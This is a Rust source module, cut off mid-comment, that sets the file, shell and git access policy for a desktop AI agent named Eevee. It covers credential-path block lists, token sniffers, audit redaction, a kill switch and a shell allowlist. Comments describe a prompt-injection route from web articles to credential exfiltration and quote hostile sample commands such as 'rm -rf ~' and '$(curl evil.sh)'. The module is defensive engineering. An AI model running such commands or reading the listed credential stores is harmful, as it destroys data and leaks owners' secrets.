//! The policy half of Eevee's machine access: what may be read, what may be
//! changed, what is refused, how a refusal is written down, and the one switch
//! that turns the whole surface off.
//!
//! # Two tiers, one difference
//!
//! The read tier is ungated and takes only structured arguments. The mutation
//! tier is gated on an owner approval and may therefore take a command string,
//! because the approval — not the argument shape — is its security boundary.
//! Everything from [`DerivedApproval`] downward exists to make that
//! boundary real rather than ceremonial: an approval the owner cannot evaluate
//! trains him to click through, and a mechanism people click through is worse
//! than no mechanism, because it also carries the belief that it works.
//!
//! # Why this is a separate module, and why it holds no I/O
//!
//! The executors live in `apps/desktop` because they touch the filesystem and
//! spawn processes, and this crate does neither — nothing under
//! `crates/eevee-runtime` opens a file. Keeping the *decisions* here means the
//! rules that matter can be tested as pure functions, and means the tool
//! descriptors in `tool_registry` and the executors that satisfy them read
//! their limits from one place instead of two that can drift.
//!
//! # The hazard this exists for
//!
//! Eevee continuously ingests untrusted web content — RSS items and article
//! bodies land in the *same* model context that emits her tool calls. An
//! ungated file reader is therefore an exfiltration primitive: a sentence in a
//! news story can propose a path, the model can read it, and the bytes then sit
//! in a context that later emits text to the owner or to a provider.
//!
//! There is no way for a tool to tell an induced read from an intended one —
//! by the time the arguments arrive, both look identical. So the check cannot
//! be on *who asked*; it has to be on *what is being asked for*. That is what
//! [`credential_refusal`] is: a shape test on the path, applied to every read,
//! every search hit, and every git blob, with no exception for "the owner
//! probably meant it".
//!
//! The policy is deliberately over-broad. A false refusal costs one honest
//! error message and a rephrase. A false allow puts an unrecoverable secret
//! into a context Eevee does not control the downstream of. The owner has
//! never wanted Eevee reading his private keys, so the asymmetry is free.

use crate::tool_executors::ExecutorBackedTool;
use eevee_actions::reversal::{IrreversibleReason, ReversalRequirement};
use eevee_kernel::{ApprovalDetailKind, ApprovalDetailSection, DerivedApproval};
use serde_json::{Map, Value};
use std::path::{Component, Path, PathBuf};

/// The most bytes any single file read returns. A 40 MB log is still usable
/// through the line range; what this bounds is how much of it can reach the
/// model context at once.
pub const MACHINE_READ_MAX_BYTES: usize = 256 * 1024;
/// The most lines one ranged read returns.
pub const MACHINE_READ_MAX_LINES: u64 = 5_000;
/// How much of a file's head is examined to decide "is this text?".
pub const MACHINE_BINARY_SNIFF_BYTES: usize = 8 * 1024;
/// Ceiling on `max_results` for a recursive search.
pub const MACHINE_SEARCH_MAX_RESULTS: u64 = 500;
/// Ceiling on how deep a recursive search descends.
pub const MACHINE_SEARCH_MAX_DEPTH: u64 = 32;
/// Each returned match line is cut to this many characters, so one minified
/// bundle line cannot swallow the whole result budget.
pub const MACHINE_SEARCH_LINE_CHARS: usize = 400;
/// Files larger than this are not searched — a search is for source and logs,
/// and reading a 2 GB archive to look for a regex is how a search over `/`
/// stops being bounded.
pub const MACHINE_SEARCH_MAX_FILE_BYTES: u64 = 8 * 1024 * 1024;
/// Ceiling on directory entries returned in one listing.
pub const MACHINE_LIST_MAX_ENTRIES: u64 = 1_000;
/// Ceiling on processes returned in one snapshot.
pub const MACHINE_PROCESS_MAX_RESULTS: u64 = 200;
/// Ceiling on git log/reflog record count.
pub const MACHINE_GIT_MAX_COUNT: u64 = 200;
/// Ceiling on the bytes of git output returned.
pub const MACHINE_GIT_MAX_OUTPUT_BYTES: usize = 256 * 1024;
/// Longest argument string written into the audit log verbatim.
pub const MACHINE_AUDIT_MAX_ARGUMENT_CHARS: usize = 512;

/// Which rule refused a path. Recorded in the audit log so a refusal can be
/// explained later without re-deriving it.
#[derive(Clone, Copy, Debug, Eq, Hash, Ord, PartialEq, PartialOrd)]
pub enum CredentialRule {
    /// A directory on the path is a credential store in its entirety.
    ProtectedDirectory,
    /// The file name itself is a well-known credential file.
    CredentialFileName,
    /// A `.env`-family file.
    EnvironmentFile,
    /// The extension is a key, keystore or encrypted-secret container.
    CredentialExtension,
    /// The bytes begin with PEM private-key armor, whatever the file is called.
    PrivateKeyContent,
}

impl CredentialRule {
    pub const fn label(self) -> &'static str {
        match self {
            Self::ProtectedDirectory => "protected_directory",
            Self::CredentialFileName => "credential_file_name",
            Self::EnvironmentFile => "environment_file",
            Self::CredentialExtension => "credential_extension",
            Self::PrivateKeyContent => "private_key_content",
        }
    }
}

/// A refusal, with the sentence Eevee says out loud.
#[derive(Clone, Copy, Debug, Eq, PartialEq)]
pub struct CredentialRefusal {
    pub rule: CredentialRule,
    pub reason: &'static str,
}

/// Directories whose *entire* contents are credential material. Matched on any
/// component, so `~/.ssh/config` and `/tmp/backup/.ssh/id_rsa` are both out.
const PROTECTED_DIRECTORY_COMPONENTS: &[&str] = &[
    ".ssh",
    ".gnupg",
    ".aws",
    ".azure",
    ".gcloud",
    ".kube",
    ".docker",
    ".password-store",
    "keychains",
    // Agent and CLI tool homes. These hold live OAuth tokens, and they were
    // the gap that mattered: `~/.codex/auth.json` on this machine carries an
    // id_token, an access_token and a refresh_token, and every rule below
    // cleared it — `.codex` was not a protected directory, `auth.json` was not
    // in the exact-name list (which has `credentials.json` but not this), the
    // extension is `json`, and the content is valid JSON so neither the
    // private-key armor check nor the binary check fired. One ungated
    // `read_file` returned all of it.
    ".codex",
    ".claude",
    ".anthropic",
    ".openai",
    ".hermes",
    ".config/gh",
    ".netlify",
    ".vercel",
    ".npm",
    ".cargo/credentials.d",
    ".gem",
    ".m2",
];

/// Children of a `.config` directory that are credential stores. `.config`
/// itself holds mostly harmless preferences, so the pair is matched rather than
/// the parent.
const PROTECTED_CONFIG_CHILDREN: &[&str] = &["gh", "gcloud", "op", "doctl", "sops", "age", "hub"];

/// Exact file names that are credential material wherever they sit.
const CREDENTIAL_FILE_NAMES: &[&str] = &[
    ".netrc",
    "_netrc",
    ".pgpass",
    ".git-credentials",
    ".npmrc",
    ".pypirc",
    ".htpasswd",
    ".dockercfg",
    "credentials",
    "credentials.json",
    // A leading dot defeated the exact-name match, and `auth.json` /
    // `token.json` are what modern CLI tools actually write their OAuth
    // material into.
    ".credentials.json",
    "auth.json",
    ".auth.json",
    "token.json",
    "tokens.json",
    ".claude.json",
    ".envrc",
    "id_rsa",
    "id_dsa",
    "id_ecdsa",
    "id_ed25519",
    "shadow",
    "master.passwd",
];

/// Extensions that mean "this is a key or a sealed secret".
const CREDENTIAL_EXTENSIONS: &[&str] = &[
    "pem",
    "key",
    "p12",
    "pfx",
    "p8",
    "jks",
    "keystore",
    "ppk",
    "asc",
    "gpg",
    "pgp",
    "kdbx",
    "ovpn",
    "mobileprovision",
    "keychain",
    "keychain-db",
];

/// The whole secret-hygiene gate, as one shape test on a path.
///
/// Call this on a **canonicalized** path. Canonicalization is what makes the
/// rule hold under symlinks and `..`: `/tmp/innocent -> ~/.ssh/id_rsa` and
/// `/Users/x/projects/../.ssh/id_rsa` both resolve to a path carrying an
/// `.ssh` component, and both are refused by the same line of code. Testing an
/// unresolved path would check the spelling instead of the target, which is the
/// classic way this kind of gate is bypassed.
pub fn credential_refusal(path: &Path) -> Option<CredentialRefusal> {
    let components = path
        .components()
        .filter_map(|component| component.as_os_str().to_str())
        .map(str::to_ascii_lowercase)
        .collect::<Vec<_>>();

    for (index, component) in components.iter().enumerate() {
        if PROTECTED_DIRECTORY_COMPONENTS.contains(&component.as_str()) {
            return Some(CredentialRefusal {
                rule: CredentialRule::ProtectedDirectory,
                reason: "that path is inside a credential store Eevee will not read",
            });
        }
        if component == ".config"
            && components
                .get(index + 1)
                .is_some_and(|child| PROTECTED_CONFIG_CHILDREN.contains(&child.as_str()))
        {
            return Some(CredentialRefusal {
                rule: CredentialRule::ProtectedDirectory,
                reason: "that path is inside a credential store Eevee will not read",
            });
        }
    }

    let name = components.last()?.as_str();
    if CREDENTIAL_FILE_NAMES.contains(&name) {
        return Some(CredentialRefusal {
            rule: CredentialRule::CredentialFileName,
            reason: "that file name is credential material Eevee will not read",
        });
    }
    if is_environment_file(name) {
        return Some(CredentialRefusal {
            rule: CredentialRule::EnvironmentFile,
            reason: "environment files routinely hold live secrets, so Eevee will not read them",
        });
    }
    // Split on the *last* dot rather than using `Path::extension`, so that
    // "id.keychain-db" and a name that is nothing but an extension are both
    // classified the same way the list spells them.
    if let Some((stem, extension)) = name.rsplit_once('.')
        && !stem.is_empty()
        && CREDENTIAL_EXTENSIONS.contains(&extension)
    {
        return Some(CredentialRefusal {
            rule: CredentialRule::CredentialExtension,
            reason: "that file extension means a private key or sealed secret",
        });
    }
    None
}

fn is_environment_file(name: &str) -> bool {
    name == ".env" || name.starts_with(".env.") || (name.len() > 4 && name.ends_with(".env"))
}

/// The content-sniff half of the policy: PEM private-key armor at the head of a
/// file, whatever the file is called.
///
/// Name rules cannot catch a key someone saved as `notes.txt`, and this is the
/// one content marker that is unambiguous — an armor line has exactly one
/// meaning. Deliberately *not* extended to things like `aws_secret_access_key`,
/// which appears in documentation and would refuse honest reads for a string
/// that is often just prose.
pub fn private_key_armor(sample: &[u8]) -> bool {
    let head = &sample[..sample.len().min(MACHINE_BINARY_SNIFF_BYTES)];
    let Ok(text) = std::str::from_utf8(head) else {
        // A private key in armor is ASCII; anything that is not valid UTF-8 at
        // the head is handled by the binary refusal instead.
        return false;
    };
    text.lines()
        .take(8)
        .any(|line| line.starts_with("-----BEGIN") && line.contains("PRIVATE KEY"))
}

/// Key names whose presence means the file is holding a live secret.
///
/// Chosen to be high-signal rather than exhaustive: each is a key a
/// credential store actually writes, and none is a word that shows up in
/// ordinary source or prose in this shape (the trailing quote/colon is part of
/// the match, so a comment mentioning "access token" does not trip it).
const CREDENTIAL_CONTENT_KEYS: &[&str] = &[
    "\"access_token\"",
    "\"refresh_token\"",
    "\"id_token\"",
    "\"client_secret\"",
    "\"private_key\"",
    "\"api_key\"",
    "\"apikey\"",
    "\"secret_access_key\"",
    "\"session_token\"",
    "aws_secret_access_key",
    "authorization: bearer ",
];

/// Whether the head of a file reads as a live credential store, whatever it is
/// called.
///
/// This exists because the path rules cannot win on their own. They are a list
/// of names someone thought of, and the names that matter keep changing:
/// `~/.codex/auth.json` cleared every one of them — not a protected directory,
/// not an exact name, extension `json`, valid UTF-8, no PEM armor — and one
/// ungated read returned an OAuth id_token, access_token and refresh_token
/// into a context that also carries untrusted article text.
///
/// So the last line of defence looks at what the bytes ARE. It only inspects
/// the sniff window, so it costs one read either way, and it deliberately
/// over-refuses: a config file that merely *mentions* `"api_key"` being
/// withheld is a visible annoyance the owner can work around, while a token
/// reaching the model is neither visible nor reversible.
pub fn credential_content(sample: &[u8]) -> bool {
    let head = &sample[..sample.len().min(MACHINE_BINARY_SNIFF_BYTES)];
    let Ok(text) = std::str::from_utf8(head) else {
        return false;
    };
    let lowered = text.to_ascii_lowercase();
    CREDENTIAL_CONTENT_KEYS
        .iter()
        .any(|key| lowered.contains(key))
}

/// Why a file is not text, or `None` if it is.
///
/// A NUL byte is the classic marker and catches nearly everything. Invalid
/// UTF-8 is the second test, but only when the invalid sequence is a real one:
/// a sample cut mid-code-point reports `error_len() == None`, and refusing that
/// would reject a perfectly good UTF-8 file for the crime of being longer than
/// the sniff window.
pub fn binary_refusal(sample: &[u8]) -> Option<&'static str> {
    if sample.contains(&0) {
        return Some("the file contains NUL bytes, so it is binary rather than text");
    }
    match std::str::from_utf8(sample) {
        Ok(_) => None,
        Err(error) if error.error_len().is_some() => {
            Some("the file is not valid UTF-8, so it is binary rather than text")
        }
        Err(_) => None,
    }
}

/// `19.5 GB` — the form in which a runaway process is obvious at a glance.
pub fn human_bytes(bytes: u64) -> String {
    const UNITS: [&str; 5] = ["B", "KB", "MB", "GB", "TB"];
    let mut value = bytes as f64;
    let mut unit = 0;
    while value >= 1024.0 && unit + 1 < UNITS.len() {
        value /= 1024.0;
        unit += 1;
    }
    if unit == 0 {
        format!("{bytes} B")
    } else {
        format!("{value:.1} {}", UNITS[unit])
    }
}

// ---------------------------------------------------------------------------
// Audit redaction
// ---------------------------------------------------------------------------

/// The keys whose values are paths, and so may need redacting before an
/// invocation is written down.
const PATH_ARGUMENT_KEYS: &[&str] = &["path", "root", "repository"];

/// Prepare a tool's arguments for the append-only log.
///
/// Two jobs. First, a path the hygiene rule refused is replaced by a marker
/// plus a short digest — the *attempt* is the thing worth recording, and the
/// digest keeps repeated attempts correlatable, but the log itself must not
/// become the place a credential path is written in clear. UI `text` is always
/// replaced by its length and digest because the field may contain a secret
/// even when the caller mislabeled it. Every other string is cut to
/// [`MACHINE_AUDIT_MAX_ARGUMENT_CHARS`], because a search pattern is
/// model-authored text and an audit row is not a place to store an essay.
///
/// Returned *content* is never logged at all — only its byte count — so this
/// function never sees file bytes.
pub fn redact_machine_access_arguments(arguments: &Value) -> Value {
    let Some(object) = arguments.as_object() else {
        return Value::Object(Map::new());
    };
    let mut redacted = Map::new();
    for (key, value) in object {
        let entry = redact_argument_value(key, value);
        redacted.insert(key.clone(), entry);
    }
    Value::Object(redacted)
}

fn redact_argument_value(key: &str, value: &Value) -> Value {
    match value {
        Value::String(text) => {
            if matches!(
                key,
                "text" | "value" | "password" | "secret" | "token" | "cookie"
            ) {
                Value::String(redacted_text_marker(text))
            } else if key == "url" {
                // Query strings routinely carry OAuth codes and one-time
                // tokens. The task ledger needs the page path, not those
                // values, and the audit log needs even less.
                Value::String(
                    crate::computer_session::sanitized_url_for_state(text)
                        .unwrap_or_else(|_| "<invalid browser URL redacted>".into()),
                )
            } else if PATH_ARGUMENT_KEYS.contains(&key)
                && credential_refusal(Path::new(text)).is_some()
            {
                Value::String(redacted_path_marker(text))
            } else {
                Value::String(bounded_argument(text))
            }
        }
        Value::Object(object) => Value::Object(
            object
                .iter()
                .map(|(nested_key, nested_value)| {
                    (
                        nested_key.clone(),
                        redact_argument_value(nested_key, nested_value),
                    )
                })
                .collect(),
        ),
        Value::Array(values) => Value::Array(
            values
                .iter()
                .map(|entry| redact_argument_value(key, entry))
                .collect(),
        ),
        other => other.clone(),
    }
}

fn bounded_argument(text: &str) -> String {
    if text.chars().count() <= MACHINE_AUDIT_MAX_ARGUMENT_CHARS {
        return text.to_string();
    }
    let mut bounded = text
        .chars()
        .take(MACHINE_AUDIT_MAX_ARGUMENT_CHARS)
        .collect::<String>();
    bounded.push('…');
    bounded
}

fn redacted_path_marker(path: &str) -> String {
    use sha2::{Digest, Sha256};
    let digest = format!("{:x}", Sha256::digest(path.as_bytes()));
    format!("<credential-path redacted sha256:{}>", &digest[..16])
}

fn redacted_text_marker(text: &str) -> String {
    use sha2::{Digest, Sha256};
    let digest = format!("{:x}", Sha256::digest(text.as_bytes()));
    format!(
        "<text redacted chars:{} sha256:{}>",
        text.chars().count(),
        &digest[..16]
    )
}

// ---------------------------------------------------------------------------
// Kill switch
// ---------------------------------------------------------------------------

/// Environment variable that disables the machine-access tier for a whole run.
pub const MACHINE_ACCESS_ENV_VAR: &str = "EEVEE_MACHINE_ACCESS";
/// File, in Eevee's application data directory, read on **every** invocation
/// so the tier can be switched while she is running — no rebuild, no restart.
pub const MACHINE_ACCESS_CONTROL_FILE: &str = "machine-access.json";

/// The resolved state of the kill switch, with the sentence explaining it.
#[derive(Clone, Debug, Eq, PartialEq)]
pub struct MachineAccessDecision {
    pub enabled: bool,
    pub reason: String,
}

/// Resolve the kill switch from its two inputs.
///
/// `environment` is the raw value of [`MACHINE_ACCESS_ENV_VAR`], if set.
/// `control_file` is `None` when the control file does not exist, `Some(Ok(_))`
/// with its contents, or `Some(Err(_))` when it exists and could not be read.
///
/// Three decisions worth stating plainly:
///
/// * **Default is enabled.** The tier exists because Eevee could not see the
///   machine she runs on; shipping it switched off would be shipping nothing.
/// * **Either input can say no, and neither can overrule the other.** A switch
///   whose purpose is to cut access must not have a combination where one
///   source silently re-enables what the other turned off, so this is an AND,
///   not a precedence order. That also removes the "which one wins" question
///   entirely.
/// * **Unreadable or malformed means off.** The file's only reason to exist is
///   to disable the tier; a corrupted one is ambiguous, and the safe reading of
///   an ambiguous stop signal is stop. The refusal names the file, so an owner
///   who did not intend it can see why in the first line of the error.
pub fn resolve_machine_access(
    environment: Option<&str>,
    control_file: Option<Result<&str, String>>,
) -> MachineAccessDecision {
    if let Some(raw) = environment {
        match parse_switch_flag(raw) {
            Some(false) => {
                return MachineAccessDecision {
                    enabled: false,
                    reason: format!("{MACHINE_ACCESS_ENV_VAR} is set to '{raw}'"),
                };
            }
            None => {
                return MachineAccessDecision {
                    enabled: false,
                    reason: format!(
                        "{MACHINE_ACCESS_ENV_VAR} is set to '{raw}', which is not on or off"
                    ),
                };
            }
            Some(true) => {}
        }
    }
    match control_file {
        None => MachineAccessDecision {
            enabled: true,
            reason: "machine access is enabled".into(),
        },
        Some(Err(error)) => MachineAccessDecision {
            enabled: false,
            reason: format!("{MACHINE_ACCESS_CONTROL_FILE} could not be read: {error}"),
        },
        Some(Ok(contents)) => match parse_control_file(contents) {
            Ok(true) => MachineAccessDecision {
                enabled: true,
                reason: "machine access is enabled".into(),
            },
            Ok(false) => MachineAccessDecision {
                enabled: false,
                reason: format!("{MACHINE_ACCESS_CONTROL_FILE} sets enabled to false"),
            },
            Err(error) => MachineAccessDecision {
                enabled: false,
                reason: format!("{MACHINE_ACCESS_CONTROL_FILE} is malformed: {error}"),
            },
        },
    }
}

fn parse_switch_flag(raw: &str) -> Option<bool> {
    match raw.trim().to_ascii_lowercase().as_str() {
        "1" | "on" | "true" | "enabled" | "yes" => Some(true),
        "0" | "off" | "false" | "disabled" | "no" => Some(false),
        _ => None,
    }
}

fn parse_control_file(contents: &str) -> Result<bool, String> {
    let parsed = serde_json::from_str::<Value>(contents)
        .map_err(|error| format!("it is not valid JSON ({error})"))?;
    parsed
        .get("enabled")
        .and_then(Value::as_bool)
        .ok_or_else(|| "it has no boolean 'enabled' field".to_string())
}

// ---------------------------------------------------------------------------
// The gated mutation tier
// ---------------------------------------------------------------------------

/// The most bytes one write may put on disk.
pub const MACHINE_WRITE_MAX_BYTES: usize = 1024 * 1024;
/// The longest shell command that may be approved. A command the owner cannot
/// read in the approval card is a command he is not really approving.
pub const MACHINE_SHELL_MAX_COMMAND_CHARS: usize = 2_000;
/// Floor and ceiling on a shell command's own deadline.
pub const MACHINE_SHELL_MIN_TIMEOUT_MS: u64 = 1_000;
pub const MACHINE_SHELL_MAX_TIMEOUT_MS: u64 = 240_000;
pub const MACHINE_SHELL_DEFAULT_TIMEOUT_MS: u64 = 60_000;
/// Cap on captured stdout and stderr, each.
pub const MACHINE_SHELL_MAX_OUTPUT_BYTES: usize = 128 * 1024;
/// The most paths one commit may name. A commit that touches more than this is
/// one the owner cannot check against the list he was shown.
pub const MACHINE_COMMIT_MAX_PATHS: usize = 100;
/// Bound on a commit message.
pub const MACHINE_COMMIT_MAX_MESSAGE_CHARS: usize = 2_000;
/// The most lines of patch either side of a write contributes to the approval
/// before it is elided in the middle.
pub const MACHINE_PATCH_PREVIEW_LINES: usize = 60;

/// Why a mutation path is refused, beyond the credential rules that apply to
/// reads as well.
#[derive(Clone, Copy, Debug, Eq, PartialEq)]
pub enum MutationRefusal {
    /// Credential material. Never readable, and still less writable.
    Credential(CredentialRule),
    /// Git's own object store, index and hooks. A hook is a script git runs;
    /// writing one turns the gated `git_commit` tool into an ungated executor
    /// of whatever that file says, which is the exact property the two-tier
    /// design exists to prevent.
    VersionControlInternals,
    /// Eevee's own application state directory: the runtime database, the
    /// activation log, and the owner's core files.
    ///
    /// The same argument as [`Self::VersionControlInternals`], one level up.
    /// Every durable thing Eevee knows has a gated tool in front of it —
    /// memory is written through `remember`, approvals through the approval
    /// flow, identity through documents that belong to the owner. A freehand
    /// file write into this directory goes around all of them at once: it can
    /// edit `runtime.sqlite3` to invent a memory the owner never gave or an
    /// approval he never granted, and it can rewrite `soul.md` to change the
    /// rules she is judged against.
    ///
    /// She reads all of it. She does not get to author it.
    OwnStateDirectory,
    /// Outside every root the owner has opened to Eevee.
    OutsideAllowedRoots,
}

/// The application-support directory name, matched as a whole path component.
pub const OWN_STATE_DIRECTORY: &str = "com.eevee.desktop";

impl MutationRefusal {
    pub fn reason(self) -> String {
        match self {
            Self::Credential(rule) => format!(
                "that path is credential material Eevee will not write [{}]",
                rule.label()
            ),
            Self::VersionControlInternals => {
                "that path is inside git's own internals, which Eevee will not write".into()
            }
            Self::OwnStateDirectory => {
                "that path is inside Eevee's own application state, which she reads but never \
                 writes by hand"
                    .into()
            }
            Self::OutsideAllowedRoots => {
                "that path is outside every directory the owner has opened to Eevee".into()
            }
        }
    }
}

/// Whether `path` sits inside any of `roots`.
///
/// Both sides must already be canonical. An allowlist rather than a denylist,
/// because a denylist of places not to write is a list of the ones somebody
/// thought of, and the interesting damage is always somewhere else.
pub fn path_within_any_root(path: &Path, roots: &[PathBuf]) -> bool {
    roots.iter().any(|root| path.starts_with(root))
}

/// Whether `path` lies inside Eevee's own application-support directory.
///
/// Matched as a whole path component, so a project directory an owner happens
/// to have named `com.eevee.desktop-notes` is untouched by it.
pub fn is_own_state(path: &Path) -> bool {
    path.components().any(|component| match component {
        Component::Normal(name) => name
            .to_str()
            .is_some_and(|name| name.eq_ignore_ascii_case(OWN_STATE_DIRECTORY)),
        _ => false,
    })
}

/// The whole write gate, as one test on a canonical path.
pub fn mutation_path_refusal(path: &Path, roots: &[PathBuf]) -> Option<MutationRefusal> {
    if let Some(refusal) = credential_refusal(path) {
        return Some(MutationRefusal::Credential(refusal.rule));
    }
    let mut components = path.components().filter_map(|component| match component {
        Component::Normal(name) => name.to_str(),
        _ => None,
    });
    // `.git` itself, not `.gitignore` — the working tree's own dotfiles are
    // ordinary files an owner edits all day.
    //
    // Both of these are checked before the root allowlist rather than after,
    // so the refusal the owner is shown names the real reason. Today Eevee's
    // state directory happens to sit outside every mutation root, which means
    // this rule is currently redundant — and that is exactly why it is written
    // down. Redundant-by-accident becomes absent the first time someone opens
    // `~/Library` as a root, and nothing would have said so.
    if components.any(|name| {
        name.eq_ignore_ascii_case(".git") || name.eq_ignore_ascii_case(OWN_STATE_DIRECTORY)
    }) {
        return Some(if is_own_state(path) {
            MutationRefusal::OwnStateDirectory
        } else {
            MutationRefusal::VersionControlInternals
        });
    }
    if !path_within_any_root(path, roots) {
        return Some(MutationRefusal::OutsideAllowedRoots);
    }
    None
}

/// Render the approval for one gated machine mutation.
///
/// `Err` means the arguments do not describe a coherent action. That happens
/// *before* an approval is minted, which is the right order: the owner is never
/// shown a decision about a call that could not have run anyway.
pub fn machine_mutation_approval(
    tool: ExecutorBackedTool,
    arguments: &Value,
) -> Result<DerivedApproval, String> {
    match tool {
        ExecutorBackedTool::MachineWriteFile => write_file_approval(arguments),
        ExecutorBackedTool::MachineRunShell => run_shell_approval(arguments),
        ExecutorBackedTool::MachineTerminateProcess => terminate_process_approval(arguments),
        ExecutorBackedTool::MachineGitCommit => git_commit_approval(arguments),
        ExecutorBackedTool::MachineGitPush => git_push_approval(arguments),
        other => Err(format!(
            "'{}' is not a gated machine mutation",
            other.tool_id()
        )),
    }
}

/// Characters that let one command become a different command.
///
/// Checked before anything else and checked against the whole string, because
/// every one of them defeats a check on the leading program: `cargo test; rm
/// -rf ~` begins with `cargo test`, and `cargo test $(curl evil.sh)` begins with
/// `cargo test` too. There is no allowlist of first words that survives
/// substitution, so the shell's own composition operators are refused outright
/// and the allowlist below never has to reason about them.
const SHELL_COMPOSITION: &[char] = &[';', '&', '|', '>', '<', '`', '\n', '\r', '(', ')', '{', '}'];

/// Commands that only look at the machine, or whose only output is rebuildable.
///
/// # Why an allowlist, and why this short one
///
/// The owner asked for Eevee to act without being prompted, and the single
/// most valuable unprompted thing she can do is run his tests and tell him what
/// broke before he asks. That needs a shell. But an arbitrary shell command is
/// not reversible by any mechanism — the existing approval says so in as many
/// words — so the only honest way to let her run *some* commands alone is to
/// name them.
///
/// Matched on the program plus, where it matters, its subcommand: `git log` is
/// an observation and `git reset` is emphatically not, so `git` alone is never
/// enough. Build commands are included because their only product is artifacts
/// that a rebuild reproduces; `cargo build` cannot lose him anything.
///
/// Anything absent keeps its approval. That is the correct default and it is
/// what happens to every command nobody has thought about yet.
const OBSERVING_COMMANDS: &[&str] = &[
    // His build and test loop — the whole point of the exercise.
    "cargo test",
    "cargo check",
    "cargo clippy",
    "cargo build",
    "cargo fmt --check",
    "npm test",
    "npm run test",
    "npm run build",
    "npm run typecheck",
    "npx vitest run",
    "npx tsc --noEmit",
    // Reading the repository's state.
    "git status",
    "git log",
    "git diff",
    "git show",
    "git branch",
    // NOT bare "git remote": that is a family, not a reader. `add`, `remove`,
    // `rename`, `set-url` and `set-head` all mutate, and a two-word prefix match
    // admits every one of them.
    "git remote -v",
    "git remote show",
    "git stash list",
    "git blame",
    // Reading the machine's state.
    "ls",
    "cat",
    "head",
    "tail",
    "wc",
    "grep",
    // NOT "rg". ripgrep's `--pre` runs an arbitrary program on every file it
    // visits, which is unprompted arbitrary code execution with no shell
    // metacharacter anywhere in the command — the allowlist would have passed
    // it. `grep` has no equivalent, and the structured `machine__search_files`
    // tool already covers searching, so nothing is lost by removing it.
    "file",
    "stat",
    "ps",
    "lsof",
    "df",
    "du",
    "uptime",
    "whoami",
    "pwd",
    "date",
    "which",
    "shasum",
    "sw_vers",
    // Deliberately absent, because each has a mode that writes and the allowlist
    // matches a prefix rather than a whole command:
    //   find    — `-delete` and `-exec` are deletion and arbitrary execution
    //   sysctl  — `-w` sets kernel state
    //   eslint  — `--fix` rewrites his source
    //   npm run lint — his lint script is free to become a fixing one later
];

/// Flags that turn an inspecting command into a writing one.
///
/// The allowlist above matches a *prefix*, which is what makes `cargo test
/// --package eevee-actions` work — and would also have made `cargo clippy
/// --fix` work, which rewrites his source. Nothing about the leading two words
/// distinguishes them.
///
/// So the two rules compose: the program must be one that observes, *and* the
/// invocation must not ask it to write. Neither is sufficient alone.
///
/// Long flags only, and that restraint is deliberate. A single letter means
/// whatever its program decides: `-i` is in-place for `sed`, internet sockets
/// for `lsof`, and case-insensitive for `grep`. Banning short flags globally
/// looks safer and is not — it silently refuses `grep -i` and `lsof -i`, which
/// are among the most ordinary things Eevee would ever want to run, and buys
/// nothing, because the only allowed program with destructive short flags is
/// handled exactly below.
const MUTATING_FLAGS: &[&str] = &[
    "--fix",
    "--write",
    "--delete",
    "-delete",
    "--exec",
    "-exec",
    "--force",
    "--in-place",
    "--output",
    "--prune",
    "--allow-dirty",
    "--move",
    "--amend",
];

/// `git branch` is the one allowed command whose *short* flags destroy things.
///
/// `-d`/`-D` delete a branch, `-m`/`-M` rename one, `-f` moves it to a different
/// commit. The plain form is an ordinary read and by far the common one, so the
/// subcommand stays on the allowlist and these are subtracted from it.
/// The only forms of `git branch` that read.
///
/// Inverted from a list of mutations to a list of permitted arguments, because
/// a denylist of flags is only as good as the enumeration: `-D` was listed and
/// `--delete` was not, `-m` was listed and `--move` was not, and bundled short
/// forms like `-dr` defeated both. A read-form allowlist cannot be beaten by a
/// flag nobody thought of — the worst case is refusing a legitimate invocation,
/// which costs one approval prompt.
const GIT_BRANCH_READ_ARGUMENTS: &[&str] = &[
    "-a",
    "-r",
    "-v",
    "-vv",
    "--list",
    "--all",
    "--remotes",
    "--verbose",
    "--contains",
    "--no-contains",
    "--merged",
    "--no-merged",
    "--show-current",
    "--sort",
];

/// Whether this exact command only observes, so Eevee may run it unprompted.
///
/// Conservative by construction: it answers `false` for anything it has not
/// been taught, and being wrong in that direction costs an approval prompt
/// rather than the owner's work.
pub fn shell_command_is_observation(command: &str) -> bool {
    let command = command.trim();
    if command.is_empty() || command.contains(SHELL_COMPOSITION) {
        return false;
    }
    // `$` alone is harmless in a path but `$(` and `${` are substitution, and
    // the parenthesis and brace are already refused above — so a bare `$` is
    // only ever a variable, which cannot introduce a new command.
    let words: Vec<&str> = command.split_whitespace().collect();
    if words
        .iter()
        .any(|word| MUTATING_FLAGS.contains(&word.trim_end_matches('=')))
    {
        return false;
    }
    // `--fix=all` and friends: the flag is still the flag with a value glued on.
    if words.iter().any(|word| {
        word.split_once('=')
            .is_some_and(|(flag, _)| MUTATING_FLAGS.contains(&flag))
    }) {
        return false;
    }
    // The one allowed subcommand whose single-letter flags destroy things. The
    // plain form stays allowed because reading the branch list is ordinary and
    // common; only these turn it into an edit.
    if words.first() == Some(&"git") && words.get(1) == Some(&"branch") {
        // Every remaining flag must be one that reads. A non-flag word is a
        // branch name or pattern, which `git branch` only treats as a *write*
        // when paired with a mutating flag — all of which are absent here.
        let readable = words.iter().skip(2).all(|word| {
            !word.starts_with('-')
                || GIT_BRANCH_READ_ARGUMENTS.contains(word)
                || word
                    .split_once('=')
                    .is_some_and(|(flag, _)| GIT_BRANCH_READ_ARGUMENTS.contains(&flag))
        });
        if !readable {
            return false;
        }
    }
    // The credential guard, extended to the one path that never had it.
    //
    // `read_file`, `search_files` and `git blame` have refused credential
    // material since the guard was written. This carve-out — the branch that
    // lets Eevee run an inspection *without* the owner's approval — reached
    // the same disk through a command string and never consulted it, so
    // `cat ~/.codex/auth.json` was an allowed observation while
    // `read_file ~/.codex/auth.json` was refused. Same file, same reader, two
    // answers, because the check lived in a different function from the gate.
    if shell_touches_credentials(&words) {
        return false;
    }

    let normalized = words.join(" ");
    OBSERVING_COMMANDS.iter().any(|allowed| {
        normalized == *allowed
            // A prefix match must stop at a word boundary, or `git showsecrets`
            // would pass as `git show`.
            || normalized
                .strip_prefix(allowed)
                .is_some_and(|rest| rest.starts_with(' '))
    })
}

/// Does any argument in this command name credential material?
///
/// Checked twice per word: once on the path as written, and once on its
/// canonical form when it resolves. The lexical pass is what catches a file
/// that does not exist yet or a relative spelling; the canonical pass is what
/// catches `/tmp/innocent -> ~/.ssh/id_rsa`, which the lexical pass cannot see
/// and which is the classic way a name-based gate is walked around.
///
/// Flags are skipped and everything else is treated as a candidate path, which
/// over-tests by design: `credential_refusal` on an ordinary word like `test`
